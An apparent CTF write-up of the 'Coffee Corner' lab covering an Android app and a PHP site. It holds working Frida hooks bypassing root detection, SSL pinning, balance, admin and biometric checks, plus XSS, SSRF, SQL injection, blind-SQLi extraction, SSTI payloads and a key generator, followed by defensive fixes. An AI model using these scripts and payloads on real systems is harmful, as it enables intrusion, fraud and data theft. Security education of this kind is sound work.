# Coffee Corner CTF

- **Source URL:** https://medium.com/@momenrezkk90/coffee-corner-ctf-a-security-journey-2a92816e1f9b?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20251014025722/https://medium.com/@momenrezkk90/coffee-corner-ctf-a-security-journey-2a92816e1f9b
- **Fetched:** 2026-12-19
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/11245 (id 11245)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# Coffee Corner CTF: A Security Journey

## From Customer to Admin — Breaking the Coffee Shop

**Author:** Moamen Rezk

## 🎯 Executive Summary

What started as a simple coffee ordering app turned into a treasure hunt through broken security controls, revealing 14 critical vulnerabilities across mobile and web platforms. This writeup chronicles the journey from a regular customer account to full administrative access, uncovering 9 flags along the way. This is the Total number of Flags in the CTF.

**The Arsenal:**

- **Mobile:** 6 vulnerabilities, 2 flags captured
- **Web:** 7 vulnerabilities, 7 flags captured
- **Total Impact:** Complete system compromise

## 📱 Part I: Breaking the Mobile App

*“The first sip is always the sweetest — but what if you could get unlimited refills?”*

## Chapter 1: Getting Past the Bouncer (Root Detection Bypass)

Every good security story starts with a gatekeeper. Coffee Corner’s mobile app had one too — a root detection mechanism that refused to run on rooted devices. Think of it as a bouncer checking IDs at the door.

**The Problem:** The app used `SparkShieldOrchestrator.performSecurityChecks()` to detect rooted devices.

**The Twist:** The bouncer was actually a hologram — all the security checks happened inside the app itself, not in some secure vault. Using Frida (think of it as a universal skeleton key for apps), I simply told the bouncer to always say “you’re good to go.”

```
Java.perform(function () {
    var Orchestrator = Java.use('com.spark.coffecornerctf.security.SparkShieldOrchestrator');
    Orchestrator.performSecurityChecks.implementation = function () {
        console.log('[BYPASS] Root detection bypassed');
        return false; // "Nothing to see here, officer"
    };
});
```
**Impact:** The front door was now wide open for all our security testing tools.

**Before :**

**After Bypass: Home Page**

## Chapter 2: Breaking the Secret Handshake (SSL Pinning Bypass)

The app used SSL certificate pinning — imagine a secret handshake between the app and server. Only those who know the exact handshake can communicate. This prevents eavesdropping through tools like Burp Suite.

**The Problem:** OkHTTP’s `CertificatePinner` and Android's `TrustManagerImpl` verified every connection.

**The Solution:** Since we had root access, we could intercept the handshake and say “I trust everyone!” With Frida, we hooked into the certificate validation and disabled it completely.

```
Java.perform(function () {
    // Tell OkHTTP to trust all certificates
    var okhttp3_CP = Java.use('okhttp3.CertificatePinner');
    okhttp3_CP.check.overload('java.lang.String', 'java.util.List').implementation = function(a, b) {
        console.log('[BYPASS] SSL Pinning bypassed for: ' + a);
        return; // Skip the handshake verification
    };
});
```
**Impact:** Now I could see every conversation between the app and server using Burp Suite — like having X-ray vision into the app’s communications.

Result: Intercept the Traffic in BurpSuite

## Chapter 3: The Infinite Money Glitch (Client-Side Balance Validation)

Remember those old video game glitches where you could get infinite coins? This was exactly that, but in a coffee app.

**The Problem:** The app checked if you had enough “coffee coins” to buy vouchers — but it did this check on your phone, not on the server.

**The Reality:** Asking the customer “do you have enough money?” instead of checking the bank account. The answer is predictable.

```
Java.perform(function () {
    var CafeBalanceGauge = Java.use('com.spark.coffecornerctf.data.CafeBalanceGauge');
    
    // Always say "yes, I can afford this"
    CafeBalanceGauge.hasSufficientBalance.implementation = function(quantity) {
        return true;
    };
    
    // Never actually deduct the cost
    CafeBalanceGauge.deductVoucherCost.implementation = function(quantity) {
        return; // Keep all the money
    };
});
```
**Impact:** Unlimited free vouchers. In a real app, this would bankrupt the business.

Before:

After:

## Chapter 4: Becoming the Manager (Horizontal Privilege Escalation)

Every system has an admin account — usually User ID 1 or similar. I discovered Coffee Corner’s admin was User ID 1005. The app checked who you were by asking… your phone.

**The Vulnerability:** The app used `BeanUserResolver` to check user identity, but this check happened locally. No server verification.

**The Exploit:** Simply tell the app “I’m user 1005 now” and watch the magic happen.

```
Java.perform(function() {
    var BeanUserResolver = Java.use('com.spark.coffecornerctf.data.BeanUserResolver');
    
    // Force admin user ID
    BeanUserResolver.getActiveUserId.implementation = function() {
        return 1005; // "I'm the manager now"
    };
    
    // Confirm admin status
    BeanUserResolver.isCurrentUserAdmin.implementation = function() {
        return true;
    };
});
```
**Result:** Admin panel unlocked.

🚩 **FLAG #1 CAPTURED:** `FLAG{SPARK_2bedf5b5-f5b2-4100-8741-d2648df890cb}`

**Before :**

**After :**

**Admin Flag: 👇**

## Chapter 5: The Fake Fingerprint (Biometric Authentication Bypass)

The admin section had a “Very Secret” screen protected by biometric authentication — fingerprint or face recognition. Sounds secure, right?

**The Problem:** The app implemented biometrics as a simple yes/no question: `BiometricValidator.validateIdentity()` returned true or false.

**Real Security:** Should use Android’s BiometricPrompt API with cryptographic keys stored in secure hardware.

**What They Did:** A simple if-statement that I could override.

```
Java.perform(function() {
    var BiometricValidator = Java.use('com.spark.coffecornerctf.ui.screens.BiometricValidator');
    
    BiometricValidator.validateIdentity.implementation = function() {
        console.log('[BYPASS] Biometric authentication bypassed');
        return true; // "Fingerprint accepted" *wink*
    };
});
```
**Discovery:** Behind the biometric wall was a developer note: *“There are some sensitive data related to admin in logs and memory.”*

This was a hint pointing to the final flag…

**Before :**

**After :**

## Chapter 6: Eavesdropping on the Logs (Sensitive Data Exposure)

Developers often use logging for debugging — `console.log()` or `Log.d()` to track what's happening. The problem? These logs stick around in production and can reveal secrets.

**The Hunt:** Armed with the hint about logs, I set up a Frida hook to intercept all log messages looking for flags.

```
Java.perform(function () {
    var Log = Java.use('android.util.Log');
    
    // Intercept all debug logs
    Log.d.overload('java.lang.String', 'java.lang.String').implementation = function(tag, msg) {
        if (msg.indexOf('SPARK{') !== -1) {
            console.log('\n🎯 FLAG CAPTURED FROM LOG');
            console.log('Flag: ' + msg);
        }
        return this.d(tag, msg);
    };
});
```
**Alternative Method:** I also found the flag was accessible via `FlagController.getSecretFlag()` - directly calling the function that held the flag.

🚩 **FLAG #2 CAPTURED:** `FLAG{SPARK_SECRET_fcd78abb-d6b3-4dd9-8d90-63ae4bf700be}`

**Result :**

## Summary of Findings

## Critical Issues Identified:

1. **Client-Side Security Controls** — All security checks (root detection, balance validation, authorization) are performed client-side and easily bypassed
2. **Insufficient Authorization** — User identity and permissions are managed on the client without server validation
3. **Weak Biometric Implementation** — Biometric authentication reduced to a simple boolean check
4. **Sensitive Data in Logs** — Critical information including flags logged in plaintext
5. **Business Logic Flaws** — Financial operations lack server-side validation

## Attack Chain Summary:

1. Bypass root detection to enable Frida instrumentation
2. Bypass SSL pinning to intercept network traffic (if needed)
3. Escalate privileges from normal user to admin (User ID 1005)
4. Capture FLAG #1 from admin interface
5. Bypass biometric authentication on “Very Secret” screen
6. Extract FLAG #2 from application logs

## Key Security Principles Violated:

- **Never trust the client** — All critical decisions must be validated server-side
- **Defense in depth** — Multiple security layers needed, not just client-side checks
- **Secure data handling** — Sensitive information must never be logged
- **Proper authentication** — Biometric auth should use platform cryptographic APIs
- **Server-side authorization** — User permissions must be enforced by the backend

**Note:** There are more than four techniques that I discovered to obtain the flags in other ways by analyzing the code and the interesting function in **JADX and** creating a **Script** to generate the flags **directly once.**

By using **JADX** and **Frida**.

**Tools used :**

**1- Android Studio emulator**

**2- Frida**

**3- JADX**

**4- ADB**

**5- VS Code**

**6- Burp Suite**

**— — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — —**

## **END OF THE MOBILE**

**— — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — —— — —**

## Now Starting with the Web

## 🌐 Part II: Breaking the Web Application

*“After conquering the mobile app, it was time to order from the website…”*

## Chapter 7: Peeking at Others’ Orders (IDOR — Insecure Direct Object Reference)

Every post in the Coffee Corner blog had a URL like `/post.php?id=5`. What happens if you change that 5 to a 1?

**The Vulnerability:** No permission checks. The app simply fetched whatever post ID you requested.

**The Attack:**

1. Normal post: `http://coffeecorner:8008/post.php?id=5` (my post)
2. Admin post: `http://coffeecorner:8008/post.php?id=1` (admin's secret post)

**The Problem:** Like having a filing cabinet where knowing the folder number lets you access anyone’s files, regardless of ownership.

🚩 **FLAG #3 CAPTURED:** `FLAG{SPARK__b122d8dbdb5d774c3ccf80fb7960459962f28630}`

## Chapter 8: Leaving a Surprise (Stored XSS)

The comment section — where customers could leave reviews. But what if instead of “Great coffee!”, you left some malicious code?

**XSS Explained:** Cross-Site Scripting is like hiding a jack-in-the-box in a comment. When someone else reads your comment, the box springs open and executes your code in their browser.

**The Payload:**

`</h6><img src=x onerror=alert(1)><h6>`
**How It Works:**

1. Close the existing HTML tag (`</h6>`)
2. Insert an image with an invalid source
3. When the image fails to load, execute JavaScript
4. Open a new tag to maintain page structure

**Real-World Impact:** This could steal cookies, redirect users, or perform actions as the victim. Imagine an admin viewing this comment and unknowingly running malicious code with their privileges.

🚩 **FLAG #4 CAPTURED:** `FLAG{SPARK__0b5bc18eddb5fd01b655f315971e83e9dc28bcf8}`

Enter the Comment :

After Submitting the Comment :

## Chapter 9: Talking to the Secret Server (SSRF)

While inspecting the profile page source code, I found something interesting — developer comments that weren’t supposed to be there:

```
/*
// Fetch avatar image from internal server
const internalUrl = 'http://internal:3000/static/images/image.png';
const flagUrl = 'http://internal:3000/flag.txt';
console.log('Hint: Try accessing', flagUrl, 'for the flag!');
console.log('Hint: The internal server might be accessible via SSRF!');
*/
```
**SSRF Explained:** Server-Side Request Forgery is like convincing a company employee to fetch documents from the restricted archive for you. You can’t access it directly, but the server can.

**The Feature:** `/fetch_avatar.php` allowed users to specify a URL to fetch profile pictures.

**The Exploit:**

```
POST /fetch_avatar.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded
```
`url=http://internal:3000/vip_validate.php`
**What Happened:** The public web server fetched content from an internal server that I couldn’t access directly from the internet.

🚩 **FLAG #5 CAPTURED:** `FLAG{SPARK__76e0e7ec0cf0daabf4cba4b6a8df81f93f5487d1}`

After making The Steps, decode the Base64 result and get the Flag :

## Chapter 10: The Master Key (SQL Injection)

The crown jewel of web vulnerabilities — SQL Injection. This is where the entire database becomes your playground.

**The Login Form:** A simple username and password field. But the backend code looked something like this:

`SELECT * FROM users WHERE username = '$username' AND password = '$password'`
**The Problem:** User input was directly inserted into the SQL query without validation.

**The Magic Payload:**

```
Username: admin' OR 1='1
Password: anything
```
**What the Query Became:**

`SELECT * FROM users WHERE username = 'admin' OR 1='1' AND password = 'anything'`
**Translation:** “Find a user where the username is ‘admin’ OR where 1 equals 1 (always true).”

Since 1=1 is always true, the query returns the admin user without checking the password. It’s like telling a door, “open if the password is correct OR if the sky is blue” — the door will always open.

**Impact:** Full admin access granted. I could now access admin-only files and features.

🚩 **FLAG #6 CAPTURED:** `FLAG{SPARK__19cac2594321d91a6fe912ad5098475ec07e2d84}`

Steps :

1-

2- When logged in as admin, it appears the admin flag in front of you on the home page of the Admin :

3- Got the Admin Privilege:

## Chapter 11: Cracking the VIP Code (Insecure Key Generation)

With admin access, I found a PHP file containing the VIP subscription key generation algorithm. This was supposed to be secret, but SQL injection gave me access.

**The Algorithm:** Keys were generated using MD5 hash with a static salt:

```
function generateExpectedVipKey($username) {
    $hash = md5($username . 'spark_subscription_salt');
    // Split hash into groups
    $g1 = strtoupper(substr($hash, 0, 5));
    $g2 = strtoupper(substr($hash, 5, 5));
    $g3 = strtoupper(substr($hash, 10, 5));
    $g4 = strtoupper(substr($hash, 15, 5));
    // Calculate checksum
    $checksum = sum_of_all_characters($g1, $g2, $g3, $g4);
    return "$g1-$g2-$g3-$g4-$checksum";
}
```
**The Problem:** Once I had the algorithm, I could generate valid VIP keys for any username without paying.

**My Python Script:**

`import hashlib`
def generate\_vip\_key(username):

h = hashlib.md5((username + 'spark\_subscription\_salt').encode()).hexdigest()

g1 = h\[0:5\].upper()

g2 = h\[5:10\].upper()

g3 = h\[10:15\].upper()

g4 = h\[15:20\].upper()

checksum = sum(ord(c) for group in (g1,g2,g3,g4) for c in group)

return f"{g1}-{g2}-{g3}-{g4}-{checksum}"print(generate\_vip\_key("test"))

**Result:** Generated my own valid VIP key and unlocked premium features.

🚩 **FLAG #7 CAPTURED:** `FLAG{SPARK__dcb64f7264c308dda063ff7c595ae7092ff63e5a}`

Steps :

1- We don’t know the Subscription key to put in and use it to get the flag:

2- After gaining access to the admin privilege, we got this file to download :

3- After that, read the code and understand it, and generate the subscription key:

4- Put the generated code in the page of the subscription code, and boom, you got the flag :

## Chapter 12: The Blind Oracle (Boolean-Based Blind SQL Injection)

The admin search functionality had another SQL injection, but this time the results weren’t displayed directly. This is called “blind” SQL injection — you can’t see the data, but you can ask yes/no questions.

**The Technique:** Like playing 20 questions with a database.

**Example Questions:**

- “Is the first character of the flag ‘F’?” → Server responds with success/failure
- “Is the second character ‘L’?” → Success/failure
- Continue until the entire flag is extracted

**The Response Indicators:**

- Success: `"Data is fetched successfully from the database"`
- Failure: `"Failed to fetch data from second server"`

**The Payload Structure:**

```
1' UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL,NULL 
WHERE (ASCII(SUBSTRING((SELECT flag FROM flags LIMIT 0,1),1,1)) = 70)-- -
```
**Translation:** “Is the ASCII value of the first character 70 (which is ‘F’)?”

**My Python Script:**

```
def extract_flag_character_by_character():
    flag = ""
    position = 1
    
    while True:
        found = False
        for ascii_value in range(32, 127):  # All printable characters
            payload = f"1' UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL,NULL WHERE (ASCII(SUBSTRING((SELECT flag FROM flags LIMIT 0,1),{position},1)) = {ascii_value})-- -"
            
            if send_payload(payload) == "success":
                flag += chr(ascii_value)
                position += 1
                found = True
                break
        
        if not found:
            break  # End of flag reached
    
    return flag
```
**Time Investment:** With a 2-second delay between requests to avoid rate limiting, extracting a 49-character flag took approximately 100 seconds per character, worst-case (trying all ASCII values).

**⚠️Note:** In this writeup, I only mention the important parts of the code related to exploiting the Blind SQL injection to retrieve the flag. However, the full code is around 350–400 lines because I made it fully automated to:

- Detect table names, column names, and row data
- Determine the flag length
- Test all characters position by position
- Print results character-by-character to construct the complete flag
- Bypass rate limiting

The complete implementation handles all these steps automatically, but I’ve focused on the core SQL injection logic for brevity.

🚩 **FLAG #8 CAPTURED:** `FLAG{WOWe06dae139dea1f78d27b569864b646c80c6642c0}`

Results :

1-

2-

3-

4- after that, test the flag one character by one and generate it, and write it fully one time :

🚩 **FLAG #8 CAPTURED:** `FLAG{WOWe06dae139dea1f78d27b569864b646c80c6642c0}`

## Chapter 13: Speaking the Server’s Language (Server-Side Template Injection)

The final boss of web vulnerabilities — Server-Side Template Injection (SSTI). This is when you can inject code into the templates that the server uses to generate web pages.

**Template Engines:** Modern web apps use template engines (like Twig for PHP) to generate HTML. They allow things like:

`Hello {{ username }}!`
Which becomes: `Hello moamen!`

**The Vulnerability:** If user input isn’t properly sanitized before being rendered in templates, you can inject template code.

**The Test:**

`{{ 7*7 }}`
If this renders as `49` instead of `{{ 7*7 }}`You have SSTI.

**The Exploit:**

Twig allows calling PHP functions through template syntax:

`{{ getenv('FLAG') }}`
**What Happened:** The template engine executed `getenv('FLAG')` on the server, which retrieved the environment variable containing the flag and displayed it directly on the page.

**Real-World Impact:** SSTI can lead to complete server compromise — reading files, executing commands, accessing databases, and more.

🚩 **FLAG #9 CAPTURED:** `FLAG{SPARK__817611f4c6fde4a9d90c0d93d68846a6ef416e83}`

Result:

**Tools used :**

**1- Burpsuite**

**2- Search Engines**

**3- VS Code**

**— — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — —**

## **End of the Web**

**— — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — — —**

## 📊 Impact Analysis

## Mobile Application (Critical)

- **Root Detection Bypass:** Enabled all subsequent attacks
- **SSL Pinning Bypass:** Exposed all API communications
- **Client-Side Validation:** Financial fraud possible
- **Privilege Escalation:** Complete admin access
- **Biometric Bypass:** Security theater exposed
- **Data in Logs:** Secrets leaked to anyone with access

## Web Application (Critical)

- **IDOR:** Complete access control bypass
- **Stored XSS:** Account takeover potential
- **SSRF:** Internal network compromise
- **SQL Injection:** Full database access
- **Key Generation:** Subscription system bypass
- **Blind SQLi:** Data exfiltration
- **SSTI:** Server compromise

## 🛡️ Defense Recommendations

## Mobile Application Security

**1. Server-Side Everything**

- Move ALL security checks to the server
- Validate user permissions server-side
- Verify balances and transactions server-side
- Never trust the client

**2. Proper Biometric Implementation**

```
// Use BiometricPrompt API with cryptographic operations
val biometricPrompt = BiometricPrompt(activity, executor, callback)
val promptInfo = BiometricPrompt.PromptInfo.Builder()
    .setTitle("Verify Identity")
    .setNegativeButtonText("Cancel")
    .build()
biometricPrompt.authenticate(promptInfo, cryptoObject)
```
**3. Certificate Pinning Best Practices**

- Use multiple pins (backup pins)
- Implement certificate transparency
- Add tamper detection for pinning removal
- Consider using SafetyNet Attestation

**4. Logging Security**

```
// Never log sensitive data
if (BuildConfig.DEBUG) {
    Log.d(TAG, "Debug info only")
}
// Use ProGuard to remove logs in production
```
## Web Application Security

**1. Parameterized Queries (ALWAYS)**

```
// WRONG
$query = "SELECT * FROM users WHERE id = " . $_GET['id'];
```
```
// RIGHT
$stmt = $pdo->prepare("SELECT * FROM users WHERE id = ?");
$stmt->execute([$_GET['id']]);
```
**2. Authorization Checks**

```
// Check ownership before access
$post = getPost($_GET['id']);
if ($post->user_id !== $_SESSION['user_id']) {
    die("Access denied");
}
```
**3. Input Sanitization & Output Encoding**

```
// Input sanitization
$comment = strip_tags($_POST['comment']);
```
```
// Output encoding
echo htmlspecialchars($comment, ENT_QUOTES, 'UTF-8');
```
**4. SSRF Prevention**

```
// Whitelist allowed domains
$allowed = ['example.com', 'cdn.example.com'];
$url_host = parse_url($_POST['url'], PHP_URL_HOST);
```
if (!in\_array($url\_host, $allowed)) {

die("Invalid URL");

}// Block internal IPs

if (filter\_var($url\_host, FILTER\_VALIDATE\_IP)) {

if (!filter\_var($url\_host, FILTER\_VALIDATE\_IP,

FILTER\_FLAG\_NO\_PRIV\_RANGE | FILTER\_FLAG\_NO\_RES\_RANGE)) {

die("Internal IPs not allowed");

}

}

**5. Secure Template Rendering**

```
// Disable dangerous functions
$twig = new \Twig\Environment($loader, [
    'autoescape' => 'html',
    'strict_variables' => true,
]);
```
```
// Don't allow function calls in templates
$twig->addExtension(new SandboxExtension($policy));
```
**6. Cryptographically Secure Key Generation**

```
// WRONG
$key = md5($username . 'static_salt');
```
```
// RIGHT
$key = bin2hex(random_bytes(32)); // Cryptographically secure random
```
## 🎓 Lessons Learned

## The Golden Rules of Security

1. **Never Trust the Client**

- All validation must happen server-side
- Client-side checks are only for UX, not security

**2. Defense in Depth**

- One security layer is never enough
- Assume each layer will be bypassed

**3. Principle of Least Privilege**

- Users should only access what they need
- Verify permissions on every request

**4. Secure by Design**

- Security should be built in, not bolted on
- Use the frameworks’ security features properly

**5. Never Log Secrets**

- Logs are accessible to many people
- Remove debug logs in production

**6. Input Validation & Output Encoding**

- Validate all input from users
- Encode all output to prevent injection

## 🏆 Conclusion

This CTF challenge beautifully demonstrated how interconnected vulnerabilities can lead to complete system compromise. From bypassing mobile security controls to exploiting web application flaws, each vulnerability built upon the previous one, creating an attack chain that exposed the entire application.

**Key Takeaways:**

- **14 vulnerabilities** discovered across mobile and web platforms
- **9 flags** captured through various exploitation techniques
- **Complete system compromise** achieved through attack chaining
- **Real-world implications** for businesses with similar security flaws

**Connect with me:**Click me 👇

[MOAMEN REZK | LinkedIn](https://www.linkedin.com/in/momen-rezk/)

*“Security is not a product, but a process” — Bruce Schneier*

**Thank You**.
